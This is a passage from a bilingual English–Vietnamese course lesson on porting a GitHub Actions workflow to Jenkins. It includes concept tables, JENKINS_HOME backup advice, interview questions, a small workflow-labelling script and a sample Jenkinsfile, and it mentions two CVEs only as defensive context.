<p>On the GitHub side: in March 2025 the popular action <code>tj-actions/changed-files</code> was injected with malicious code that exposed secrets in CI logs (CVE-2025-30066). Existing tags were re-pointed to the malicious commit, so <code>@v…</code> offered no protection; pinning by SHA keeps the version you reviewed.</p>
<p>On the Jenkins side: everything important gathers on the controller. CVE-2024-23897 in Jenkins' built-in CLI (command-line interface), published on 24 January 2024, allowed arbitrary files on the controller to be read and could lead to remote code execution. It was a flaw in core, not in an add-on plugin. Plugins add more code into that same place.</p>
<p>Defence: use the LTS (long-term support) line and watch the Security Advisories page, install as few plugins as possible, remove unused ones (a removed plugin's configuration stays behind, and the plugin only truly stops after a controller restart), and do not let builds run on the built-in node. The Jenkins documentation states that builds there have the same access to the controller's file system as the Jenkins process itself.</p>

<h3>The state lives on the controller: JENKINS_HOME</h3>
<p>This is the biggest operational difference. With GitHub Actions on GitHub.com, wiping your computer loses nothing: workflows are in the repository, and GitHub keeps secrets and run history. With Jenkins, <strong>JENKINS_HOME</strong> (the controller's data folder; <code>/var/jenkins_home</code> in the Docker image) is the dispatch office's ledger and safe. Losing it loses many things the repository does not have.</p>
<div class="lz-stack">
<div class="lz-layer"><span class="lz-k">In Git</span><span class="lz-v">Source code, Jenkinsfile, ci/ scripts. Clone again and you have them.</span></div>
<div class="lz-layer"><span class="lz-k">In JENKINS_HOME</span><span class="lz-v">System configuration, job configuration, build history, archived artifacts, installed plugins, encrypted credentials.</span></div>
<div class="lz-layer"><span class="lz-k">On agents</span><span class="lz-v">Workspaces and hand-installed tools. Convenient, but never a source of truth.</span></div>
</div>
<p>See it yourself in your lab:</p>
<pre><code class="language-bash">cd jgc-lab/lab
docker compose exec jenkins ls /var/jenkins_home
docker compose exec jenkins ls /var/jenkins_home/jobs
docker compose exec jenkins ls /var/jenkins_home/plugins</code></pre>
<div class="callout warn"><p><strong>Not run in this lesson (the authoring machine may not use Docker) — on your machine you should see:</strong> the first command lists, among many entries, <code>config.xml</code>, <code>jobs</code> and <code>plugins</code>; the second has folders named after the jobs you created; the last has plugin files ending in <code>.jpi</code> or <code>.hpi</code>. <strong>Done when:</strong> you find the folder of the <code>jgc-dau-vet</code> job. Do not open or print the contents of the <code>secrets</code> folder.</p></div>
<p>The consequence: Jenkins must be backed up and restores must be rehearsed. The backup documentation also says <em>never</em> to include <code>master.key</code> (the root key used to decrypt secrets) in the same backup. What each folder holds and what to copy: <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-1-3-jenkins-home">lesson 1.3</a>. Turning configuration back into code with JCasC (Configuration as Code): <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-5-2-jcasc">lesson 5.2</a>.</p>

<h3>What if…</h3>
<ul>
<li><strong>What if you push and no build starts?</strong> A Jenkinsfile in the repository is not enough. Check that the job exists, points at the right branch and path, and that the signal from Git can reach the controller. A controller on <code>127.0.0.1</code>, as in the lab, cannot be called by GitLab.com.</li>
<li><strong>What if a build sits in the queue forever?</strong> Read the reason shown in the queue, then compare the label in <code>agent</code> with the labels of the online nodes.</li>
<li><strong>What if you get "No such DSL method"?</strong> Jenkins does not know that step name. Usually a plugin or shared library is missing; sometimes the name is just mistyped.</li>
<li><strong>What if two <code>parallel</code> stages write the same file in one workspace?</strong> They trample each other. Two GitHub jobs cannot, because they are on two machines.</li>
</ul>

<h3>cuongthai.com: when Jenkins is not needed yet</h3>
<p>cuongthai.com is one VPS running Docker Compose. GitHub Actions only runs lint and typecheck, images are built on a home machine, and deployment is a script run by hand. Moving to Jenkins now would add a server to patch, back up and watch for disk space, with no team that needs to share it. Staying put is reasonable.</p>
<p>Jenkins is worth considering when a client requires it, code may not leave the internal network, builds need special machines, or many teams need one shared, company-run place. The "old workspace" lesson does apply right away: a home build machine also keeps state between builds. cuongthai.com once served a half-finished build missing a route (2 July 2026) and added a post-deploy check as a result; that incident had nothing to do with Jenkins, but it shows that "the build finished" is not enough to trust.</p>

<h3>How companies do it</h3>
<ul>
<li>The <code>Jenkinsfile</code> lives in the repository and is reviewed like code. Long commands live in scripts; the pipeline file only calls them.</li>
<li>Usually a person or team owns the controller. New plugins are requested, not installed by yourself on a shared system.</li>
<li>Builds do not run on the controller. Agents are cleaned or single-use.</li>
<li>Interns are often given "fix the red pipeline" or "port this job to a Jenkinsfile". Do this first: make the matches / changes / yours table as in demo 1, then ask your mentor about the "yours" lines.</li>
<li>When porting, run both pipelines side by side for a while and compare results before switching the old one off. The new one must not deploy to production during the comparison.</li>
</ul>

<h3>What interviewers will ask</h3>
<p><strong>1. (intern/fresher) "What does a GitHub Actions runner correspond to in Jenkins?"</strong><br>Sample answer: "The closest is an agent. The controller coordinates, agents do the work, each has a number of executors, and the pipeline selects agents by label." Follow-up: "So how do they differ?" — a GitHub-hosted runner is a new machine, a permanent agent keeps state. Common mistake: calling the controller the runner.</p>
<p><strong>2. (fresher) "Is a GitHub Actions job the same as a Jenkins stage?"</strong><br>Sample answer: "Not really. A job has its own runner and jobs are parallel by default. Stages run in order and, when the agent is declared at the top, share a workspace." Follow-up: "If two stages run on two machines, how do files travel?" — <code>stash</code>/<code>unstash</code> for small files, an artifact repository for large ones. Common mistake: saying <code>archiveArtifacts</code> is the way to pass files between stages.</p>
<p><strong>3. (1–2 years) "The pipeline is green on Jenkins but red on a new machine. What do you suspect?"</strong><br>Sample answer: "Leftover state on the agent: an old workspace, hand-installed tools, a cache. I clean the workspace, rebuild on a clean agent to reproduce it, and compare tool versions." Follow-up: "Cleaning everything is slow, what then?" — a dependency cache keyed on the lockfile, kept outside the workspace. Common mistake: re-running until it turns green.</p>
<p><strong>4. (3+ years) "How would you plan moving dozens of workflows to Jenkins?"</strong><br>Sample answer: "Inventory triggers, secrets and actions in use; sort them into matches, changes and yours; put repeated parts in a shared library; fix a minimal, version-pinned plugin list; run side by side, compare, switch gradually." Follow-up: "Biggest risk?" — the controller becomes a shared point of failure and the place holding every secret. Common mistake: talking only about syntax.</p>

<h3>🧪 Practice (15–20 min)</h3>
<div class="callout ok"><ol>
<li>Run <code>node 01-doi-chieu.mjs</code>. Copy the <code>TU_LO</code> lines onto paper and write one sentence for each: what you will do about it in Jenkins.</li>
<li>Add a <code>uses: actions/cache@v4</code> step to the <code>test</code> job in <code>ci.yml</code> (with <code>with:</code> containing <code>path: ~/.npm</code> and <code>key: npm-lab</code>) and run again.</li>
<li>Run <code>./02-workspace.sh</code>. Then answer: which part of the script plays "the previous build left rubbish"?</li>
<li>Add the line <code>archiveArtifacts 'bao-cao/*.xml'</code> right under the <code>junit</code> line in <code>Jenkinsfile.ke-thua</code> and run <code>node 03-muon-controller.mjs</code> again.</li>
</ol>
<p><strong>Done when:</strong> step 2 prints an extra <code>TU_LO</code> line containing <code>actions/cache@v4</code>; step 3 shows two green lines first and two red lines last; step 4 adds an <code>archiveArtifacts</code> line marked "Jenkins Core".</p>
<p><strong>Suggested answers (read after trying):</strong></p>
<ul>
<li><strong>Step 1:</strong> <code>permissions</code> → limit what the Git credential or token used by the job may do (here reading the repository is enough). <code>setup-node</code> (listed twice, once per job) → preinstall Node 22 on the agent, or use a <code>node:22</code> docker agent.</li>
<li><strong>Step 3:</strong> the run <code>chay "build 1, thư mục mới"</code> (build 1, new folder) executes <code>sh build.sh</code> and creates <code>dist/gia.mjs</code>. That file is still there for build 2, so the test can read it although the source was renamed.</li>
</ul></div>

<h3>🗂 Key terms</h3>
<div class="kv-grid">
<div class="kv"><span class="k">Controller</span><span class="v">The central process that stores configuration, loads plugins and coordinates work.</span></div>
<div class="kv"><span class="k">Agent</span><span class="v">A machine or container connected to the controller to execute work.</span></div>
<div class="kv"><span class="k">Workspace</span><span class="v">The folder on a node where a build runs; typically left behind afterwards.</span></div>
<div class="kv"><span class="k">Stage</span><span class="v">A distinct part of a pipeline, such as Test or Deploy.</span></div>
<div class="kv"><span class="k">Plugin</span><span class="v">An extension of Jenkins, installed on the controller for every job.</span></div>
<div class="kv"><span class="k">JENKINS_HOME</span><span class="v">Where the controller keeps configuration, history, plugins and encrypted secrets.</span></div>
<div class="kv"><span class="k">Porting</span><span class="v">Rewriting a pipeline for another tool while keeping its behaviour.</span></div>
</div>

<h3>📌 Summary</h3>
<ul>
<li>A Jenkins "job" is the large configured item, closer to a workflow than to a GitHub job; one execution is a build.</li>
<li>runner ↔ agent, <code>runs-on</code> ↔ label, job ↔ stage, but a stage does not get a new machine by itself.</li>
<li>Workspaces are typically left between builds and can produce false green results; clean them on purpose.</li>
<li>An action is chosen per workflow; a plugin is installed on the controller and shared by everyone.</li>
<li>JENKINS_HOME holds state that Git does not, so Jenkins must be backed up, patched and watched.</li>
<li>A good port starts with an inventory: matches, changes meaning, yours to handle.</li>
</ul>
<a class="link-card" href="https://www.jenkins.io/doc/book/glossary/" target="_blank" rel="noopener">
  <span class="lc-ico">📖</span>
  <span class="lc-body"><span class="lc-title">Jenkins — Glossary</span><span class="lc-sub">Job, build, node, executor, workspace as Jenkins defines them.</span></span>
</a>
<a class="link-card" href="https://www.jenkins.io/doc/book/pipeline/syntax/" target="_blank" rel="noopener">
  <span class="lc-ico">📐</span>
  <span class="lc-body"><span class="lc-title">Jenkins — Pipeline Syntax</span><span class="lc-sub">agent, options, post, input and the other directives.</span></span>
</a>
<a class="link-card" href="https://www.jenkins.io/doc/pipeline/steps/workflow-basic-steps/" target="_blank" rel="noopener">
  <span class="lc-ico">🧱</span>
  <span class="lc-body"><span class="lc-title">Pipeline: Basic Steps</span><span class="lc-sub">stash, unstash and deleteDir, with their limits.</span></span>
</a>
<a class="link-card" href="https://www.jenkins.io/doc/pipeline/steps/workflow-durable-task-step/" target="_blank" rel="noopener">
  <span class="lc-ico">🐚</span>
  <span class="lc-body"><span class="lc-title">Pipeline: Nodes and Processes</span><span class="lc-sub">How the sh step runs your shell.</span></span>
</a>
<a class="link-card" href="https://www.jenkins.io/doc/book/pipeline/multibranch/" target="_blank" rel="noopener">
  <span class="lc-ico">🌿</span>
  <span class="lc-body"><span class="lc-title">Jenkins — Multibranch Pipeline</span><span class="lc-sub">Branch discovery and BRANCH_NAME.</span></span>
</a>
<a class="link-card" href="https://plugins.jenkins.io/git/" target="_blank" rel="noopener">
  <span class="lc-ico">🧹</span>
  <span class="lc-body"><span class="lc-title">Git plugin</span><span class="lc-sub">GIT_COMMIT and the clean-before-checkout option.</span></span>
</a>
<a class="link-card" href="https://www.jenkins.io/doc/book/managing/plugins/" target="_blank" rel="noopener">
  <span class="lc-ico">🔌</span>
  <span class="lc-body"><span class="lc-title">Jenkins — Managing Plugins</span><span class="lc-sub">Installing, dependencies, uninstalling.</span></span>
</a>
<a class="link-card" href="https://github.com/jenkinsci/docker" target="_blank" rel="noopener">
  <span class="lc-ico">🐳</span>
  <span class="lc-body"><span class="lc-title">jenkinsci/docker</span><span class="lc-sub">The official image and jenkins-plugin-cli.</span></span>
</a>
<a class="link-card" href="https://www.jenkins.io/doc/book/system-administration/backing-up/" target="_blank" rel="noopener">
  <span class="lc-ico">💾</span>
  <span class="lc-body"><span class="lc-title">Jenkins — Backing-up</span><span class="lc-sub">What is inside JENKINS_HOME and what to protect.</span></span>
</a>
<a class="link-card" href="https://www.jenkins.io/doc/book/security/controller-isolation/" target="_blank" rel="noopener">
  <span class="lc-ico">🛡️</span>
  <span class="lc-body"><span class="lc-title">Jenkins — Controller Isolation</span><span class="lc-sub">Why builds should not run on the built-in node.</span></span>
</a>
<a class="link-card" href="https://www.jenkins.io/security/advisory/2024-01-24/" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">Advisory 2024-01-24 (CVE-2024-23897)</span><span class="lc-sub">The project’s own account of the CLI flaw.</span></span>
</a>
<a class="link-card" href="https://github.com/advisories/GHSA-mrrh-fwg8-r2c3" target="_blank" rel="noopener">
  <span class="lc-ico">⚠️</span>
  <span class="lc-body"><span class="lc-title">GHSA-mrrh-fwg8-r2c3 (tj-actions)</span><span class="lc-sub">The compromised action of March 2025.</span></span>
</a>
<a class="link-card" href="https://docs.github.com/en/actions" target="_blank" rel="noopener">
  <span class="lc-ico">➡️</span>
  <span class="lc-body"><span class="lc-title">GitHub Actions documentation</span><span class="lc-sub">To compare back.</span></span>
</a>
<a class="link-card" href="https://github.com/rhysd/actionlint" target="_blank" rel="noopener">
  <span class="lc-ico">✅</span>
  <span class="lc-body"><span class="lc-title">actionlint</span><span class="lc-sub">Workflow linter used in step 1.</span></span>
</a>
</div>
<div class="ml-vi">
<span class="eyebrow">Chương 1 · Bài 1.1 · Đối chiếu với GitHub Actions</span>
<h2>Đa số từ của GitHub Actions có bạn ghép bên Jenkins, nhưng bạn ghép nào cũng khác một chỗ</h2>
<p class="lead">Bài này trả lời: cái gì trong GitHub Actions mang sang Jenkins được gần nguyên, cái gì cùng chỗ đứng mà khác nghĩa, và cái gì bạn phải tự lo. Học xong, bạn đọc được một workflow và nói trước được bản Jenkins của nó sẽ vấp ở đâu.</p>

<p>Tình huống thường gặp khi OJT (thực tập tại doanh nghiệp): người hướng dẫn nói "khách chỉ cho dùng Jenkins, em chuyển <code>ci.yml</code> của mình sang đó đi". Bạn đã biết GitHub Actions, nên việc có vẻ chỉ là đổi cú pháp. Phần lớn những giờ mất trong việc này lại đến từ <em>những giả định bạn mang theo mà không biết</em>.</p>

<div class="callout ok"><p>↪ Đã học ở <a href="/courses/github-actions/learn?lessonSlug=ga-0-2-bon-tang">GitHub Actions 0.2 — Workflow, job, bước, runner</a> và <a href="/courses/github-actions/learn?lessonSlug=ga-0-3-doc-mot-workflow">0.3 — Đọc một workflow thật</a>: workflow (quy trình tự động) là tệp YAML; job (công việc) chạy trên runner (máy chạy) của riêng nó, các job song song trừ khi có <code>needs</code>; step (bước) chạy lần lượt và dừng ở lỗi đầu tiên. Bài này không giảng lại bốn ý đó, chỉ đem chúng ra so với Jenkins.</p></div>

<h3>Liên tưởng: gọi xe công nghệ và nuôi một hãng taxi</h3>
<p>Dùng runner do GitHub cấp giống gọi xe công nghệ: mỗi job là một cuốc, một chiếc xe sạch tới đón, xong việc xe đi mất. Bạn không lo bảo dưỡng.</p>
<p>Dùng Jenkins giống tự nuôi một hãng taxi. <strong>Controller</strong> (bộ điều khiển) là tổng đài: nhận cuốc, xếp hàng, ghi sổ, giữ két. <strong>Agent</strong> (máy làm việc) là xe của hãng. <strong>Executor</strong> (suất chạy) là số ghế trống để nhận việc trên mỗi xe. <strong>Label</strong> (nhãn) là yêu cầu kiểu "xe 7 chỗ". Xe của hãng không biến mất sau cuốc: rác của khách hôm qua vẫn nằm trên ghế nếu không ai dọn. Câu cuối này giải thích gần hết những bất ngờ trong bài.</p>

<h3>Trước hết: cùng một chữ, khác nghĩa</h3>
<p>Ba chữ sau hay làm hai người nói chuyện mà không hiểu nhau. Định nghĩa phía Jenkins lấy theo trang Glossary (bảng thuật ngữ) chính thức.</p>
<table>
<thead><tr><th>Chữ</th><th>Trong GitHub Actions</th><th>Trong Jenkins</th></tr></thead>
<tbody>
<tr><td><strong>job</strong></td><td>Một nhóm bước chạy trên một runner, nằm <em>bên trong</em> workflow.</td><td>Bản mô tả công việc do người dùng cấu hình, hiện thành một mục trên giao diện. Nó là thứ <em>bên ngoài</em>, gần với cả workflow. "Project" là tên cũ của nó.</td></tr>
<tr><td><strong>run / build</strong></td><td><em>Run</em>: một lần chạy workflow.</td><td><em>Build</em>: kết quả một lần chạy job. "Build #42" không có nghĩa là "chỉ biên dịch".</td></tr>
<tr><td><strong>executor</strong></td><td>Không dùng chữ này cho runner.</td><td>Một suất làm việc trên một node. (GitLab Runner lại dùng "executor" để chỉ <em>cách</em> chạy job.)</td></tr>
</tbody>
</table>
<p>Thêm một cặp nữa. <strong>Node</strong> (nút máy) trong Jenkins là mọi máy chạy được việc, gồm các agent và <em>built-in node</em> (nút dựng sẵn, tức chính máy controller). Đừng nhầm với Node.js.</p>
<div class="pitfall co-tieu-de"><p><strong>Bẫy — "chạy lại cái job test giúp anh".</strong> Người quen GitHub Actions tưởng là chạy lại một chặng. Người quen Jenkins nói "job" là cả mục trên giao diện, bấm Build Now là chạy lại toàn bộ pipeline, có thể gồm cả deploy. Cách tránh: trước khi bấm, hỏi "job nào, hay stage nào", và đọc xem job đó có những stage gì.</p></div>

<h3>Bản đồ ba loại: khớp, đổi nghĩa, tự lo</h3>
<div class="lz-stack">
<div class="lz-layer"><span class="lz-k">KHỚP</span><span class="lz-v">Mang sang gần nguyên: lệnh shell, biến môi trường, giới hạn thời gian.</span></div>
<div class="lz-layer"><span class="lz-k">ĐỔI NGHĨA</span><span class="lz-v">Có chỗ tương ứng nhưng hành vi khác: job, runner, needs, artifact, sự kiện kích hoạt.</span></div>
<div class="lz-layer"><span class="lz-k">TỰ LO</span><span class="lz-v">GitHub làm hộ, Jenkins để bạn quyết: chuẩn bị máy, dọn máy, nâng cấp, sao lưu.</span></div>
</div>
<table>
<thead><tr><th>GitHub Actions</th><th>Jenkins (declarative)</th><th>Chỗ khác cần nhớ</th></tr></thead>
<tbody>
<tr><td>workflow (<code>.github/workflows/*.yml</code>)</td><td>Pipeline (<code>Jenkinsfile</code>)</td><td>Jenkins còn cần một job trên giao diện trỏ tới repo.</td></tr>
<tr><td>job</td><td><code>stage</code></td><td>Stage không tự có máy mới.</td></tr>
<tr><td>step <code>run:</code></td><td>step <code>sh</code> (Windows: <code>bat</code>)</td><td><code>sh</code> mặc định chạy với cờ <code>-xe</code>: <code>-x</code> in từng lệnh ra log trước khi chạy, <code>-e</code> dừng ngay khi một lệnh trả mã lỗi.</td></tr>
<tr><td>runner</td><td>agent (node)</td><td>Bạn dựng và nuôi agent.</td></tr>
<tr><td><code>runs-on</code></td><td><code>agent { label '...' }</code></td><td>Không máy nào khớp nhãn thì build nằm chờ.</td></tr>
<tr><td><code>needs</code></td><td>thứ tự stage, <code>parallel</code></td><td>Stage viết trước chạy trước.</td></tr>
<tr><td><code>env</code></td><td><code>environment { }</code></td><td>Gần như một-một.</td></tr>
<tr><td><code>if:</code></td><td><code>when { }</code>, <code>post { }</code></td><td><code>if: always()</code> thành khối <code>post</code>.</td></tr>
<tr><td><code>secrets.X</code></td><td>Credentials, <code>withCredentials</code></td><td>Kho nằm trên controller; học ở chương 4.</td></tr>
<tr><td><code>upload-artifact</code></td><td><code>archiveArtifacts</code>, <code>stash</code></td><td>Hai việc khác nhau, xem bên dưới.</td></tr>
<tr><td><code>on:</code></td><td>webhook, <code>triggers { }</code>, Multibranch</td><td>Một phần cấu hình nằm ngoài tệp.</td></tr>
<tr><td><code>uses:</code> (action)</td><td>plugin, shared library</td><td>Không phải một đổi một.</td></tr>
</tbody>
</table>
<p>Biến có sẵn cũng đổi tên: <code>GITHUB_SHA</code> thành <code>GIT_COMMIT</code> (do plugin Git đặt), <code>GITHUB_RUN_NUMBER</code> gần với <code>BUILD_NUMBER</code>, <code>GITHUB_WORKSPACE</code> gần với <code>WORKSPACE</code>. Tên nhánh <code>GITHUB_REF_NAME</code> gần với <code>BRANCH_NAME</code>, nhưng biến này có ở <strong>Multibranch Pipeline</strong> (loại job tự phát hiện mọi nhánh có Jenkinsfile), đừng trông đợi nó ở job Pipeline thường. Bên GitLab CI có bản đồ riêng, sẽ học ở <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-6-1-neu-da-hoc-gha">bài 6.1</a>.</p>

<h3>workflow ↔ pipeline, runner ↔ agent: đường đi của một lần chạy</h3>
<p>Với GitHub Actions, bạn push là đủ: nền tảng đã đọc sẵn thư mục workflows. Với Jenkins, phải có người nối dây trước.</p>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">GitHub · 1</span><span class="lz-t">push</span><span class="lz-d">GitHub tự đọc tệp trong .github/workflows.</span></div>
<div class="lz-step"><span class="lz-k">GitHub · 2</span><span class="lz-t">mỗi job một runner</span><span class="lz-d">Runner do GitHub cấp được chuẩn bị mới, checkout là bước bạn tự khai.</span></div>
<div class="lz-step"><span class="lz-k">GitHub · 3</span><span class="lz-t">log và artifact</span><span class="lz-d">GitHub giữ. Bạn không quản đĩa.</span></div>
</div>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">Jenkins · 0</span><span class="lz-t">tạo job một lần</span><span class="lz-d">Trên controller: chọn repo, chọn đường dẫn Jenkinsfile, gắn credential đọc repo.</span></div>
<div class="lz-step"><span class="lz-k">Jenkins · 1</span><span class="lz-t">tín hiệu</span><span class="lz-d">Webhook, lịch, hoặc người bấm Build Now.</span></div>
<div class="lz-step"><span class="lz-k">Jenkins · 2</span><span class="lz-t">hàng đợi</span><span class="lz-d">Controller chờ một node khớp nhãn còn executor trống.</span></div>
<div class="lz-step"><span class="lz-k">Jenkins · 3</span><span class="lz-t">agent chạy</span><span class="lz-d">Declarative mặc định checkout mã giúp bạn, rồi chạy các stage trong workspace (thư mục làm việc).</span></div>
<div class="lz-step"><span class="lz-k">Jenkins · 4</span><span class="lz-t">lưu trên controller</span><span class="lz-d">Log, lịch sử, artifact nằm trên đĩa của bạn.</span></div>
</div>
<p><em>Webhook</em> là lời gọi HTTP mà máy chủ Git gửi đi khi có sự kiện. Chi tiết agent nối vào controller và cách hàng đợi hoạt động sẽ học ở <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-1-2-controller-agent">bài 1.2</a>.</p>

<h3>Chạy thử từng bước 1: dò một workflow trước khi port</h3>
<p><em>Port</em> nghĩa là chuyển một thứ sang nền khác mà giữ hành vi. Trước khi viết dòng Groovy nào, hãy liệt kê mọi thứ cần chuyển. Tạo thư mục <code>jgc-lab/b11</code>. Cần Node 22 trở lên, đã <code>npm install js-yaml@4</code> trong <code>jgc-lab</code>, và có <code>actionlint</code> (công cụ soát workflow; cài theo trang chính thức). Đây là <code>ci.yml</code>, bản gốc cho cả bài:</p>
<pre><code class="language-yaml">name: ci
on:
  push:
    branches: [main]
  pull_request:
    branches: [main]
permissions:
  contents: read
concurrency:
  group: ci-&#36;{{ github.ref }}
env:
  PORT: "3000"
jobs:
  test:
    runs-on: ubuntu-24.04
    timeout-minutes: 10
    steps:
      - uses: actions/checkout@v4
      - uses: actions/setup-node@v4
        with:
          node-version: 22
      - run: ./ci/test.sh
  smoke:
    needs: test
    runs-on: ubuntu-24.04
    timeout-minutes: 10
    steps:
      - uses: actions/checkout@v4
      - uses: actions/setup-node@v4
        with:
          node-version: 22
      - run: ./ci/smoke.sh &gt; smoke.log 2&gt;&amp;1
      - uses: actions/upload-artifact@v4
        if: always()
        with:
          name: smoke-log
          path: smoke.log</code></pre>
<p>Chương trình <code>01-doi-chieu.mjs</code> đọc đúng tệp đó và dán nhãn từng dòng: <code>KHOP</code> (khớp), <code>DOI</code> (đổi nghĩa), <code>TU_LO</code> (tự lo). Luật dán nhãn là do bài này đặt để bạn thấy bức tranh, không phải chuẩn của Jenkins.</p>
<pre><code class="language-javascript">// Đọc workflow GitHub Actions và in từng thứ sẽ thành gì bên Jenkins.
import fs from 'node:fs';
import { execFileSync } from 'node:child_process';
import { fileURLToPath } from 'node:url';
import yaml from 'js-yaml';

const tep = fileURLToPath(new URL('./ci.yml', import.meta.url));
execFileSync('actionlint', [tep]); // lỗi thì dừng ngay tại đây
console.log('actionlint ci.yml: không có lỗi');
console.log('BẢNG ĐỐI CHIẾU MINH HOẠ (không phải công cụ chuyển đổi chính thức, không phải Jenkins)');
const wf = yaml.load(fs.readFileSync(tep, 'utf8'));
// KHOP = gần như một-một | DOI = có chỗ tương ứng nhưng nghĩa khác | TU_LO = phải tự thiết kế
const in1 = (loai, gha, jenkins) =&gt; console.log(&#96;&#36;{loai.padEnd(6)}&#36;{gha.padEnd(30)}-&gt; &#36;{jenkins}&#96;);

in1('DOI', 'on: ' + Object.keys(wf.on).join(', '), 'webhook + Multibranch Pipeline');
if (wf.permissions) in1('TU_LO', 'permissions', 'quyền của credential và tài khoản Git');
if (wf.concurrency) in1('DOI', 'concurrency', 'options { disableConcurrentBuilds() }');
if (wf.env) in1('KHOP', 'env', 'environment { }');
for (const [ten, job] of Object.entries(wf.jobs)) {
  in1('DOI', &#96;jobs.&#36;{ten}&#96;, &#96;stage('&#36;{ten}')&#96;);
  in1('DOI', &#96;  runs-on: &#36;{job['runs-on']}&#96;, "agent { label '...' }");
  if (job['timeout-minutes']) in1('KHOP', '  timeout-minutes', 'options { timeout(...) }');
  if (job.needs) in1('DOI', &#96;  needs: &#36;{job.needs}&#96;, 'viết stage sau stage cần chờ');
  for (const b of job.steps) {
    if (b.run) in1('KHOP', '  run:', "sh '...'");
    else if (b.uses.startsWith('actions/checkout')) in1('DOI', '  uses: checkout', 'checkout mặc định của agent');
    else if (b.uses.startsWith('actions/setup-node')) in1('TU_LO', '  uses: setup-node', 'cài sẵn Node trên agent, hoặc agent docker');
    else if (b.uses.startsWith('actions/upload-artifact')) in1('DOI', '  uses: upload-artifact', 'archiveArtifacts / stash');
    else in1('TU_LO', &#96;  uses: &#36;{b.uses}&#96;, 'tìm plugin, hoặc viết script');
    if (b.if) in1('DOI', &#96;  if: &#36;{b.if}&#96;, 'post { always { } }');
  }
}</code></pre>
<p>Chạy <code>node 01-doi-chieu.mjs</code>. Output chạy thật trên máy soạn (macOS arm64, Node 26.8.1):</p>
<div class="out">actionlint ci.yml: không có lỗi
BẢNG ĐỐI CHIẾU MINH HOẠ (không phải công cụ chuyển đổi chính thức, không phải Jenkins)
DOI   on: push, pull_request        -&gt; webhook + Multibranch Pipeline
TU_LO permissions                   -&gt; quyền của credential và tài khoản Git
DOI   concurrency                   -&gt; options { disableConcurrentBuilds() }
KHOP  env                           -&gt; environment { }
DOI   jobs.test                     -&gt; stage('test')
DOI     runs-on: ubuntu-24.04       -&gt; agent { label '...' }
KHOP    timeout-minutes             -&gt; options { timeout(...) }
DOI     uses: checkout              -&gt; checkout mặc định của agent
TU_LO   uses: setup-node            -&gt; cài sẵn Node trên agent, hoặc agent docker
KHOP    run:                        -&gt; sh '...'
DOI   jobs.smoke                    -&gt; stage('smoke')
DOI     runs-on: ubuntu-24.04       -&gt; agent { label '...' }
KHOP    timeout-minutes             -&gt; options { timeout(...) }
DOI     needs: test                 -&gt; viết stage sau stage cần chờ
DOI     uses: checkout              -&gt; checkout mặc định của agent
TU_LO   uses: setup-node            -&gt; cài sẵn Node trên agent, hoặc agent docker
KHOP    run:                        -&gt; sh '...'
DOI     uses: upload-artifact       -&gt; archiveArtifacts / stash
DOI     if: always()                -&gt; post { always { } }</div>
<p>Đọc cột đầu. Chỉ vài dòng <code>KHOP</code>, và đó đều là chuyện nhỏ. Những dòng quyết định pipeline có đúng không thì rơi vào <code>DOI</code> và <code>TU_LO</code>. <code>setup-node</code> là ví dụ rõ nhất: một dòng bên GitHub, còn bên Jenkins là câu hỏi "Node đến từ đâu?". Ba câu trả lời thường gặp: cài sẵn trên agent, chạy trong container <code>node:22</code> (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-3-1-docker-agent">bài 3.1</a>), hoặc dùng plugin NodeJS.</p>

<h3>Bản port đầu tiên</h3>
<p>Đây là một cách viết lại <code>ci.yml</code> thành <code>Jenkinsfile</code>. Hai job thành hai stage, và thêm một stage dọn thư mục (lý do ở mục sau). Ví dụ giả định agent mang nhãn <code>linux</code> đã có sẵn Node 22, Git và <code>curl</code>, như agent của <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-0-1-lab">lab 0.1</a>.</p>
<pre><code class="language-text">pipeline {
  agent { label 'linux' }
  options {
    timeout(time: 10, unit: 'MINUTES')
    disableConcurrentBuilds()
  }
  environment {
    PORT = '3000'
  }
  stages {
    stage('Clean') {
      steps {
        sh 'git clean -fdx'
      }
    }
    stage('Test') {
      steps {
        sh './ci/test.sh'
      }
    }
    stage('Smoke') {
      steps {
        sh './ci/smoke.sh &gt; smoke.log 2&gt;&amp;1'
      }
    }
  }
  post {
    always {
      archiveArtifacts artifacts: 'smoke.log', allowEmptyArchive: true
    }
  }
}</code></pre>
<div class="callout warn"><p><strong>Chưa chạy trong bài (máy soạn không có Jenkins) — trên máy bạn, cần thấy:</strong> đặt tệp này thay cho <code>Jenkinsfile</code> của repo <code>labflow</code> trên một nhánh thử, cho job đọc nhánh đó, rồi <strong>bấm Build Now</strong> (push không tự khởi động build). Giao diện phải hiện ba stage Clean, Test, Smoke theo thứ tự; mỗi lệnh <code>sh</code> được in ra log trước khi chạy; trang của build có tệp <code>smoke.log</code> để tải. <strong>Đạt khi:</strong> build xanh và mở được <code>smoke.log</code> thấy dòng <code>SMOKE OK</code>.</p></div>
<p>Những chỗ <em>không</em> giống bản gốc, bạn nên ghi đủ vào mô tả merge request (yêu cầu gộp nhánh):</p>
<ul>
<li><strong>Kích hoạt.</strong> Tệp này không có gì tương ứng <code>on: push</code> và <code>on: pull_request</code>. Với job của <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-0-1-lab">lab 0.1</a>, push xong sẽ không có gì chạy: bạn phải bấm <strong>Build Now</strong>.</li>
<li><strong>Phiên bản Node.</strong> Bản gốc ghim Node 22 bằng <code>setup-node</code>. Bản này không ghim gì, agent có Node nào thì dùng Node đó.</li>
<li><strong>Quyền.</strong> Không có gì thay <code>permissions: contents: read</code>. Quyền đọc hay ghi repo do credential (thông tin đăng nhập) Git gắn cho job quyết định, nằm ngoài tệp.</li>
<li><strong>Thời hạn.</strong> <code>timeout</code> ở đây tính cho cả pipeline, còn <code>timeout-minutes</code> bản gốc tính cho từng job.</li>
<li><strong>Chạy chồng.</strong> <code>disableConcurrentBuilds()</code> cấm hai build của <em>cùng một job Jenkins</em> chạy cùng lúc. Phạm vi và cách chờ được giải thích ngay dưới đây.</li>
</ul>
